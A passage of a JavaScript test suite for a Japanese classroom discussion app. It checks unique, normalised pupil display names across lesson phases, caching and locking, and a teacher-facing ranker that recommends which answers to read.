  ['あおい', ' あ お い ', 'アオイ', 'ｱｵｲ', 'あおい！', '「あおい」'].forEach((name) => {
    const res = submitAs(h, 'b@example.com', think(lessonId, { name }));
    assert.equal(res.success, false, `「${name}」が通った`);
    assert.equal(res.error, 'NAME_TAKEN');
    assert.match(res.message, /ほかの人がもう使っています/);
  });
  assert.equal(sheet._data.length, 2, '断った投稿の行は足さない');

  // 名字を付ければ送れる
  const ok = submitAs(h, 'b@example.com', think(lessonId, { name: 'たなか あおい' }));
  assert.equal(ok.success, true, ok.message);
  assert.deepEqual(namesByEmail(sheet), { 'a@example.com': 'あおい', 'b@example.com': 'たなか あおい' });
});

test('名前: 自分の名前は今まで通り使える。一度決まった名前は、端末が何を送っても変わらない', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const sheet = h.nativeSheets.get('phase1');
  submitAs(h, 'a@example.com', think(lessonId, { name: 'あおい' }));
  submitAs(h, 'b@example.com', think(lessonId, { name: 'ぼたん' }));

  // 置き直し (同じ名前)
  const again = submitAs(h, 'a@example.com', think(lessonId, { name: 'あおい', numericX: 5, reason: 'やっぱり' }));
  assert.equal(again.success, true, again.message);
  assert.equal(again.data.updated, true);
  assert.equal(sheet._data.length, 3, '行は増えない');
  assert.equal(sheet._data[1][4], 5, '位置は新しくなる');

  // 端末がほかの子の名前・別の名前・空を送ってきても、記録する名前は自分のメールの名前のまま
  ['ぼたん', 'べつのなまえ', ''].forEach((name) => {
    const res = submitAs(h, 'a@example.com', think(lessonId, { name }));
    assert.equal(res.success, true, `名前「${name}」で断られた: ${res.message}`);
    assert.deepEqual(namesByEmail(sheet), { 'a@example.com': 'あおい', 'b@example.com': 'ぼたん' });
  });
});

test('名前: 対応が無い児童の初回は、入れた名前がそのメールの名前になる', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const sheet = h.nativeSheets.get('phase1');

  const first = submitAs(h, 'new@example.com', think(lessonId, { name: '  はるき\u0007 ' }));
  assert.equal(first.success, true, first.message);
  assert.equal(sheet._data[1][3], 'はるき', '制御文字と前後の空白を落として書く (従来どおり)');

  // 名前を送らない投稿は、空のまま受け付ける (従来どおり)。あとで名前を送れば、そこで決まる
  assert.equal(submitAs(h, 'noname@example.com', think(lessonId)).success, true);
  assert.equal(sheet._data[2][3], '');
  assert.equal(submitAs(h, 'noname@example.com', think(lessonId, { name: 'はるき' })).error, 'NAME_TAKEN', '空だった子も、ほかの子の名前は使えない');
  assert.equal(sheet._data[2][3], '', '断られたら名前は空のまま');
  assert.equal(submitAs(h, 'noname@example.com', think(lessonId, { name: 'なつみ' })).success, true);
  assert.equal(sheet._data[2][3], 'なつみ');
  assert.equal(sheet._data.length, 3);
});

test('名前: 前のフェーズで決まった名前を、あとのフェーズでも使う (ほかの子は名乗れない)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);          // a=あおい, b=ぼたん, c=ちひろ
  advanceAsTeacher(h, lessonId, 3);     // もう一度考える
  const sheet = h.nativeSheets.get('phase4');

  // 端末を替えて名前を聞き直された子が、ほかの子の名前を入れても、自分の名前で記録される
  assert.equal(submitAs(h, 'b@example.com', rethink(lessonId, { name: 'あおい' })).success, true);
  // 端末に名前が残っていない (空で送る) 子も、前のフェーズの名前で記録される
  assert.equal(submitAs(h, 'c@example.com', rethink(lessonId)).success, true);
  // 「考える」で送っていない子は、すでにいる子の名前を名乗れない (その子がまだ送っていなくても)
  const late = submitAs(h, 'late@example.com', rethink(lessonId, { name: 'あおい' }));
  assert.equal(late.error, 'NAME_TAKEN');
  assert.equal(submitAs(h, 'late@example.com', rethink(lessonId, { name: 'おそい' })).success, true);
  assert.equal(submitAs(h, 'a@example.com', rethink(lessonId, { name: 'あおい' })).success, true);

  assert.deepEqual(namesByEmail(sheet), {
    'b@example.com': 'ぼたん', 'c@example.com': 'ちひろ', 'late@example.com': 'おそい', 'a@example.com': 'あおい'
  });

  // 先生の一覧と授業後の見取りにも、サーバが決めた名前が出る
  h.setEmail('teacher@example.com');
  const live = h.context.getLessonLiveAnswers('u1', lessonId);
  assert.deepEqual(Array.from(live.data.rows).map(r => r.name).sort(), ['あおい', 'おそい', 'ちひろ', 'ぼたん']);
});

test('名前: 先生が戻ったフェーズでは、先のフェーズで決まった名前も見る', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  advanceAsTeacher(h, lessonId, 3);
  assert.equal(submitAs(h, 'late@example.com', rethink(lessonId, { name: 'おそい' })).success, true);
  advanceAsTeacher(h, lessonId, 0);     // 「考える」に戻る
  assert.equal(submitAs(h, 'x@example.com', think(lessonId, { name: 'おそい' })).error, 'NAME_TAKEN');
  assert.equal(submitAs(h, 'late@example.com', think(lessonId, { name: 'ちがうなまえ' })).success, true);
  assert.equal(h.nativeSheets.get('phase1')._data[1][3], 'おそい', '先のフェーズで決まった名前で記録する');
});

test('名前: 匿名 (名前を出さない既定) は今まで通り。名前を送らなくても投稿でき、児童同士には名前を出さない', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  // 名前なしの投稿は何人でも通る (空の名前どうしは「同じ名前」と扱わない)
  ['p@example.com', 'q@example.com', 'r@example.com'].forEach((email) => {
    const res = submitAs(h, email, think(lessonId));
    assert.equal(res.success, true, res.message);
  });
  const sheet = h.nativeSheets.get('phase1');
  assert.deepEqual(sheet._data.slice(1).map(r => r[3]), ['', '', '']);

  // 名前を出すかどうかの既定 (出さない) は変えていない
  const lessonJson = JSON.parse(h.lessonsSheet._data[1][10]);
  lessonJson.phases.forEach((p, i) => {
    const patch = h.context.__buildPhaseConfigPatch_(p, lessonJson, lessonId);
    assert.equal(patch.displaySettings.showNames, false, `phase ${i} で名前が見える設定になっている`);
  });
  // 名前が無い児童は、先生の一覧ではメールで見分ける (行にメールが付いている)
  h.setEmail('teacher@example.com');
  const live = h.context.getLessonLiveAnswers('u1', lessonId);
  assert.deepEqual(Array.from(live.data.rows).map(r => [r.name, r.email]),
    [['', 'p@example.com'], ['', 'q@example.com'], ['', 'r@example.com']]);
});

test('名前: 前のフェーズのシートが読めないときは、名前を空にして考えだけ受け付ける (ログに名前は出さない)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);
  advanceAsTeacher(h, lessonId, 3);
  const phase1 = h.nativeSheets.get('phase1');
  const origRange = phase1.getDataRange;
  phase1.getDataRange = () => ({ getValues: () => [] });   // 429 などで読めない
  const { warns } = captureLogs(h);

  const res = submitAs(h, 'late@example.com', rethink(lessonId, { name: 'あおい' }));
  assert.equal(res.success, true, '確かめられないからといって、考えを失わせない');
  const sheet = h.nativeSheets.get('phase4');
  assert.equal(sheet._data[1][3], '', '確かめられない名前は書かない');
  const warned = warns.filter(w => /name unverified/.test(w));
  assert.equal(warned.length, 1, '黙って落とさない');
  assert.equal(/あおい/.test(warned[0]), false, 'ログに名前を出さない');
  assert.equal(/late@example\.com/.test(warned[0]), false, 'ログにメールをそのまま出さない');

  // 読めるようになってから送り直すと、そこで照合される
  phase1.getDataRange = origRange;
  assert.equal(submitAs(h, 'late@example.com', rethink(lessonId, { name: 'あおい' })).error, 'NAME_TAKEN');
  assert.equal(submitAs(h, 'late@example.com', rethink(lessonId, { name: 'おそい' })).success, true);
  assert.equal(sheet._data[1][3], 'おそい');
  assert.equal(sheet._data.length, 2, '行は増えない');
});

test('名前: 最初の入力フェーズではほかのシートを読まない。あとのフェーズでも前のシートを読むのは 1 回', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  withMemCache(h);
  const reads = {};
  h.nativeSheets.forEach((sh, name) => {
    const orig = sh.getDataRange;
    reads[name] = 0;
    sh.getDataRange = function () { reads[name]++; return orig.apply(this, arguments); };
  });

  ['a', 'b', 'c'].forEach((id, i) => {
    assert.equal(submitAs(h, `${id}@example.com`, think(lessonId, { name: 'なまえ' + i })).success, true);
  });
  assert.equal(reads.phase1, 3, '自分の行を探す 1 回ずつだけ (名前の照合で読み足さない)');
  assert.equal(reads.phase4, 0, 'まだ開いていないフェーズのシートは読まない');

  advanceAsTeacher(h, lessonId, 3);
  reads.phase1 = 0;
  ['a', 'b', 'c'].forEach((id, i) => {
    assert.equal(submitAs(h, `${id}@example.com`, rethink(lessonId, { name: 'なまえ' + i })).success, true);
  });
  assert.equal(reads.phase1, 1, '前のフェーズの名前は覚えておき、投稿のたびに読み直さない (読み取り上限を焼かない)');
  // 一度名前が入った子の置き直しは、前のフェーズを見にも行かない
  reads.phase1 = 0;
  h.context.CacheService = undefined;
  assert.equal(submitAs(h, 'a@example.com', rethink(lessonId, { name: 'なまえ0' })).success, true);
  assert.equal(reads.phase1, 0);
});

test('名前: 同じ名前を同時に初めて名乗っても 1 人にしか付かないよう、名前ごとの lock を取る', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const calls = [];
  const released = [];
  h.context.answerSheetStructLockKey_ = () => 'struct';
  h.context.acquireCacheLock_ = (key, opts) => { calls.push({ key, opts }); return 'tok' + calls.length; };
  h.context.releaseCacheLock_ = (key, tok) => released.push([key, tok]);

  assert.equal(submitAs(h, 'a@example.com', think(lessonId, { name: ' アオイ ' })).success, true);
  assert.deepEqual(calls.map(c => c.key), [
    `lesson_submit:${lessonId}:0:a@example.com`,
    `lesson_name:${lessonId}:あおい`
  ], '書き方が違っても同じ名前は同じ lock');
  assert.deepEqual(released, [[calls[1].key, 'tok2'], [calls[0].key, 'tok1']], '両方外す');

  // 同じ名前の別の投稿が書いている最中 (名前の lock が取れない) は、書かずに断る。投稿の lock は外す
  calls.length = 0;
  released.length = 0;
  h.context.acquireCacheLock_ = (key) => { calls.push({ key }); return key.startsWith('lesson_name:') ? null : 'tok'; };
  const before = h.nativeSheets.get('phase1')._data.length;
  const busy = submitAs(h, 'b@example.com', think(lessonId, { name: 'あおい' }));
  assert.equal(busy.error, 'SUBMIT_BUSY');
  assert.equal(h.nativeSheets.get('phase1')._data.length, before, '行を足さない');
  assert.deepEqual(released, [[`lesson_submit:${lessonId}:0:b@example.com`, 'tok']]);
});

test('__lessonNameKey_: 空白・全角半角・かなの種類・記号の違いをそろえる (別の名前は別のまま)', () => {
  const h = loadContext();
  const key = h.context.__lessonNameKey_;
  assert.equal(key('たなか　あおい'), key('たなかあおい'));
  assert.equal(key('タナカ アオイ'), key('たなかあおい'));
  assert.equal(key('ＴＡＲＯ'), key('taro'));
  assert.equal(key("'+太郎"), key('+太郎'), "シートに ' 付きで書いた名前と、読んだ名前が同じになる");
  assert.equal(key('+太郎'), key('太郎'));
  assert.notEqual(key('あおい'), key('あおい2'));
  assert.notEqual(key('たなかあおい'), key('あおい'));
  assert.notEqual(key('!!'), key('??'), '記号だけの名前どうしを同じにしない');
  assert.equal(key(''), '');
  assert.equal(key(null), '');
});

test('__lessonNameKey_: 画面に出ない文字を足しても同じ名前になる (見た目が同じ別の名前を作れない)', () => {
  const h = loadContext();
  const key = h.context.__lessonNameKey_;
  const invisible = [
    '️',         // 異体字セレクタ
    '︀',
    '\u{E0100}',      // 異体字セレクタ (漢字の字形)
    '​',         // ゼロ幅スペース
    '‍',         // ゼロ幅接合子
    '⁠',         // 語の接合子
    '­',         // ソフトハイフン
    '‮',         // 右から左への上書き
    '؜',         // アラビア文字の向きの印
    'ㅤ',         // ハングルの埋め草 (空白に見える)
    '﻿'
  ];
  invisible.forEach((ch) => {
    const code = 'U+' + ch.codePointAt(0).toString(16).toUpperCase();
    assert.equal(key('あおい' + ch), key('あおい'), code + ' を後ろに足す');
    assert.equal(key('あ' + ch + 'おい'), key('あおい'), code + ' を間に挟む');
    assert.equal(key(ch + 'あおい'), key('あおい'), code + ' を前に足す');
    assert.equal(key('!' + ch + '!'), key('!!'), code + ' を記号だけの名前に挟む');
    assert.equal(key("'" + ch + '+太郎'), key('+太郎'), code + " を先頭の ' の後ろに挟む");
  });
  // 見える違いは別の名前のまま
  assert.notEqual(key('あおい'), key('あおき'));
  assert.notEqual(key('はな'), key('ばな'), '濁点は見える違い');
});

test('__lessonNamePairsTtl_: フェーズが進んだ直後は短く、落ち着いたら長く覚える', () => {
  const h = loadContext();
  const ttl = h.context.__lessonNamePairsTtl_;
  const at = Date.parse('2026-01-15T01:00:00.000Z');
  const trans = [{ ts: '2026-01-15T00:00:00.000Z', from: null, to: 0 }, { ts: '2026-01-15T01:00:00.000Z', from: 0, to: 3 }];
  assert.equal(ttl(trans, at), 15, '進んだ瞬間');
  assert.equal(ttl(trans, at + 119999), 15, '進んで 120 秒たつまで');
  assert.equal(ttl(trans, at + 120000), 300, '落ち着いた後');
  assert.equal(ttl(trans, at - 5000), 15, '遷移の時刻が先 (時計のずれ) なら短い側');
  assert.equal(ttl([{ from: 0, to: 3 }], at), 15, '時刻が無ければ短い側');
  assert.equal(ttl([{ ts: 'こわれた値', from: 0, to: 3 }], at), 15, '時刻が読めなければ短い側');
  assert.equal(ttl([], at), 15, '遷移が無ければ短い側');
});

test('名前: フェーズが進んだ直後に読んだ前のフェーズの名前は、短くしか覚えない (遅れて書かれた名前を拾い直せる)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const store = withMemCache(h);
  const saved = [];
  h.context.saveToCacheWithSizeCheck_ = (k, v, ttl) => {
    if (k.startsWith('lesson_names_')) saved.push({ key: k, ttl });
    store.set(k, JSON.stringify(v));
    return true;
  };
  assert.equal(submitAs(h, 'a@example.com', think(lessonId, { name: 'あおい' })).success, true);
  advanceAsTeacher(h, lessonId, 3);
  assert.equal(submitAs(h, 'b@example.com', rethink(lessonId, { name: 'みどり' })).success, true);
  assert.equal(saved.length, 1);
  assert.equal(saved[0].ttl, 15, '進んだ直後は 15 秒');

  // 進む前に始まっていた送信が、いま前のフェーズのシートに書かれた
  h.nativeSheets.get('phase1').appendRow(['t', 'late@example.com', '', 'おくれ', 1, 1, 'r', '']);
  // 覚えたままの間は見えない (ここが 300 秒だったのが元の穴)。切れた後は読み直すので、もう名乗れない
  store.delete(saved[0].key);
  assert.equal(submitAs(h, 'c@example.com', rethink(lessonId, { name: 'おくれ' })).error, 'NAME_TAKEN');
});

test('__findOwnLessonRow_: capture を渡すと読んだ全行を返す (名前の照合で同じシートを読み直さない)', () => {
  const h = loadContext();
  const sheet = createSheet(['ts', 'email', 'class', 'name', 'x', 'y', 'reason', 'insight'], 'phase1');
  sheet.appendRow(['t1', 'a@example.com', '', 'あおい', 1, 1, 'r', '']);
  let reads = 0;
  const orig = sheet.getDataRange;
  sheet.getDataRange = () => { reads++; return orig(); };
  const capture = {};
  assert.equal(h.context.__findOwnLessonRow_(sheet, 'a@example.com', capture), 2);
  assert.equal(reads, 1);
  assert.deepEqual(Array.from(h.context.__lessonNamePairsFromSheetData_(capture.data)).map(p => Array.from(p)),
    [['a@example.com', 'あおい']]);
});

// =====================================================================
// おすすめ (先生が読む候補) — __recommendLessonAnswers_ / 注目する言葉
//
// Why: 授業中の操作を ☆ だけにするため、読む候補を自動で選ぶ。選び方がずれると
//   同じ立場の回答ばかり並ぶ・☆ 済みが居座る、になるので、基準と多様性を pin する。
// =====================================================================

function recRow(rowIndex, x, y, reason, extra) {
  return Object.assign({
    rowIndex, email: 'r' + rowIndex + '@example.com', timestamp: '2026-11-18T00:00:' + String(rowIndex).padStart(2, '0') + 'Z',
    numericX: x, numericY: y, reason, addedInsight: '', highlight: false, hidden: false
  }, extra || {});
}

test('__recommendLessonAnswers_: 側ごとに、注目する言葉を含む回答を先頭にして返す', () => {
  const h = loadContext();
  const rows = [
    recRow(2, 2, 3, 'どちらとも言えないが長めに理由を書いた'),
    recRow(3, 2, 3, 'ピエロは許せないと思った'),
    recRow(4, 4, 3, 'とくにない'),
    recRow(5, 4, 3, '許せないけれど、がんばりは分かる')
  ];
  const rec = Array.from(h.context.__recommendLessonAnswers_(rows, { focusWords: ['許せない', 'がんば'], boardMode: 'matrix' }));
  const low = rec.filter(r => r.side === 'low');
  const high = rec.filter(r => r.side === 'high');
  assert.deepEqual(low.map(r => r.rowIndex), [3, 2], '左寄り: 言葉に当たった回答が先、次に理由の長い回答');
  assert.deepEqual(high.map(r => r.rowIndex), [5, 4], '右寄りも同じ');
  assert.equal(low[0].email, 'r3@example.com');
  assert.equal(low[0].reasons[0].label, '言葉：許せない');
  assert.equal(high[0].reasons[0].label, '言葉：許せない・がんば');
  assert.deepEqual(Array.from(low[1].reasons).map(x => x.kind), ['detail'], '基準に当たらない回答は「理由がくわしい」');
});

test('__recommendLessonAnswers_: 全角半角・空白の違いは同じ言葉として当てる', () => {
  const h = loadContext();
  const rows = [recRow(2, 3, 3, 'ＡＢＣ　だと思う')];
  const rec = Array.from(h.context.__recommendLessonAnswers_(rows, { focusWords: ['abc だ'], boardMode: 'matrix' }));
  assert.equal(rec[0].reasons[0].kind, 'word');
});

test('__recommendLessonAnswers_: ☆ 済みの回答も候補に入れる (☆ の有無で評価を変えない)。「見せない」は外す', () => {
  const h = loadContext();
  const rows = [
    recRow(2, 3, 3, '許せない', { highlight: true }),
    recRow(3, 3, 3, '許せない', { hidden: true }),
    recRow(4, 3, 3, '許せない')
  ];
  const rec = Array.from(h.context.__recommendLessonAnswers_(rows, { focusWords: ['許せない'], boardMode: 'matrix' }));
  assert.deepEqual(rec.map(r => r.rowIndex), [2, 4]);
});

test('__recommendLessonAnswers_: 基準に当たる回答が無い側も空にしない (理由の長い回答を出す。理由が空なら出さない)', () => {
  const h = loadContext();
  const rows = [
    recRow(2, 4, 3, '短い'), recRow(3, 4, 3, 'こちらのほうが長い理由'), recRow(4, 4, 3, ''),
    recRow(5, 2, 3, 'ひとりだけ左')
  ];
  const rec = Array.from(h.context.__recommendLessonAnswers_(rows, { boardMode: 'matrix' }));
  assert.deepEqual(rec.filter(r => r.side === 'high').map(r => r.rowIndex), [3, 2], '長い順。理由が空の 4 行目は出さない');
  const left = rec.filter(r => r.side === 'low');
  assert.deepEqual(left.map(r => r.rowIndex), [5]);
  assert.deepEqual(Array.from(left[0].reasons).map(x => x.kind), ['few', 'detail'], '4 人中 1 人 = 少数の立場');
});

test('__recommendLessonAnswers_: 端の立場と書き足しは、側の中で先に来る', () => {
  const h = loadContext();
  const rows = [
    recRow(2, 4, 3, 'とても長い理由を書いているが、基準には当たらない回答'),
    recRow(3, 5, 3, '端'),
    recRow(4, 4, 3, '短い', { addedInsight: '友だちの考えで気づいた' })
  ];
  const rec = Array.from(h.context.__recommendLessonAnswers_(rows, { boardMode: 'matrix' }));
  assert.deepEqual(rec.map(r => r.rowIndex), [3, 4, 2]);
  assert.equal(rec[0].reasons[0].kind, 'edge');
  assert.equal(rec[1].reasons[0].kind, 'added');
});

test('__recommendLessonAnswers_: 側ごとの候補は 6 件まで', () => {
  const h = loadContext();
  const rows = [];
  for (let i = 2; i < 12; i++) rows.push(recRow(i, 5, 3, '許せない ' + i));
  const rec = Array.from(h.context.__recommendLessonAnswers_(rows, { focusWords: ['許せない'], boardMode: 'matrix' }));
  assert.deepEqual(rec.map(r => r.rowIndex), [2, 3, 4, 5, 6, 7], '同じ強さなら先に届いた順');
});

test('__recommendLessonAnswers_: 位置の動きは順位に使わず、事実として札に添えるだけ', () => {
  const h = loadContext();
  const rows = [recRow(2, 4, 3, '位置は同じだが言葉を使った。許せない'), recRow(3, 4, 3, '大きく動いた')];
  const prevByEmail = {
    'r2@example.com': { numericX: 4, numericY: 3 },
    'r3@example.com': { numericX: 1, numericY: 3 }
  };
  const rec = Array.from(h.context.__recommendLessonAnswers_(rows, { focusWords: ['許せない'], boardMode: 'matrix', prevByEmail }));
  assert.deepEqual(rec.map(r => r.rowIndex), [2, 3], '動いた児童を上にしない (位置でなく理由で見取る)');
  assert.deepEqual(Array.from(rec[0].reasons).map(x => x.kind), ['word', 'same']);
  assert.deepEqual(Array.from(rec[1].reasons).map(x => x.kind), ['detail', 'moved']);
  assert.equal(rec[1].reasons[1].label, '● から動いた');
});

test('__normalizeFocusWords_: 文字列も配列も受け、重複・空を落として 15 個・20 字までにする', () => {
  const h = loadContext();
  assert.deepEqual(Array.from(h.context.__normalizeFocusWords_('許せない、 思いやり,許せない,,')), ['許せない', '思いやり']);
  assert.equal(Array.from(h.context.__normalizeFocusWords_(Array.from({ length: 30 }, (_, i) => 'w' + i))).length, 15);
  assert.equal(Array.from(h.context.__normalizeFocusWords_(['あ'.repeat(50)]))[0].length, 20);
  assert.deepEqual(Array.from(h.context.__normalizeFocusWords_(null)), []);
});

test('updateLessonDraft: 注目する言葉は実行中でも直せて、一覧のおすすめに効く', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);

  const before = h.context.getLessonLiveAnswers('u1', lessonId);
  const res = h.context.updateLessonDraft('u1', lessonId, 'focusWords', '迷う、迷う, ');
  assert.equal(res.success, true, res.message);
  assert.deepEqual(Array.from(res.data.lesson.lessonJson.focusWords), ['迷う'], '形はサーバがそろえる');

  const after = h.context.getLessonLiveAnswers('u1', lessonId, { sinceSig: before.data.sig });
  assert.notEqual(after.data.unchanged, true, '言葉を変えたら一覧を取り直させる (sig が変わる)');
  assert.deepEqual(Array.from(after.data.focusWords), ['迷う']);
  const rec = Array.from(after.data.recommend);
  assert.deepEqual(rec.map(r => r.side), ['low', 'mid', 'high'], '3 人が左・まん中・右に 1 人ずつ');
  assert.equal(rec[1].rowIndex, 3, '「迷う」と書いた児童はまん中');
  assert.equal(rec[1].reasons[0].label, '言葉：迷う');
});

test('getLessonLiveAnswers: 「もう一度考える」では前のフェーズのシートを 1 回だけ読み、未提出とおすすめの両方に使う', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);
  advanceAsTeacher(h, lessonId, 3);
  submitAs(h, 'a@example.com', { lessonId, phaseIndex: 3, numericX: 5, numericY: 2, reason: '考えが変わった', class: '6年1組', name: 'あおい' });
  h.setEmail('teacher@example.com');

  const reads = {};
  const original = h.context.__readAllLessonRows_;
  h.context.__readAllLessonRows_ = (p, opts) => {
    reads[p.sheetName] = (reads[p.sheetName] || 0) + 1;
    return original(p, opts);
  };
  const res = h.context.getLessonLiveAnswers('u1', lessonId);
  h.context.__readAllLessonRows_ = original;

  assert.equal(res.success, true, res.message);
  assert.equal(reads.phase1, 1, '前の入力フェーズ (考える) のシートは 1 回だけ: ' + JSON.stringify(reads));
  assert.deepEqual(Array.from(res.data.pending).map(p => p.name).sort(), ['ちひろ', 'ぼたん'], '未提出は今までどおり');
  const rec = Array.from(res.data.recommend);
  assert.equal(rec.length, 1);
  assert.ok(Array.from(rec[0].reasons).some(w => w.kind === 'moved'), '● からの動きも同じ読みから出る');
});

test('__prevInputPhaseForSource_: 最初の入力フェーズには前が無い。あとのフェーズは直前の入力フェーズを返す', () => {
  const h = loadContext();
  const phases = [
    { sheetName: 'p1', screenRole: 'input' }, { sheetName: '', screenRole: 'browse' },
    { sheetName: '', screenRole: 'discuss' }, { sheetName: 'p4', screenRole: 'reinput' },
    { sheetName: '', screenRole: 'reflect' }
  ];
  assert.equal(h.context.__prevInputPhaseForSource_(phases, 0, 'p1'), null);
  assert.equal(h.context.__prevInputPhaseForSource_(phases, 1, 'p1'), null, '「出会う」は「考える」のシートを見ている');
  assert.equal(h.context.__prevInputPhaseForSource_(phases, 3, 'p4').sheetName, 'p1');
  assert.equal(h.context.__prevInputPhaseForSource_(phases, 4, 'p4').sheetName, 'p1', '「ふりかえる」は「もう一度考える」のシートを見ている');
});
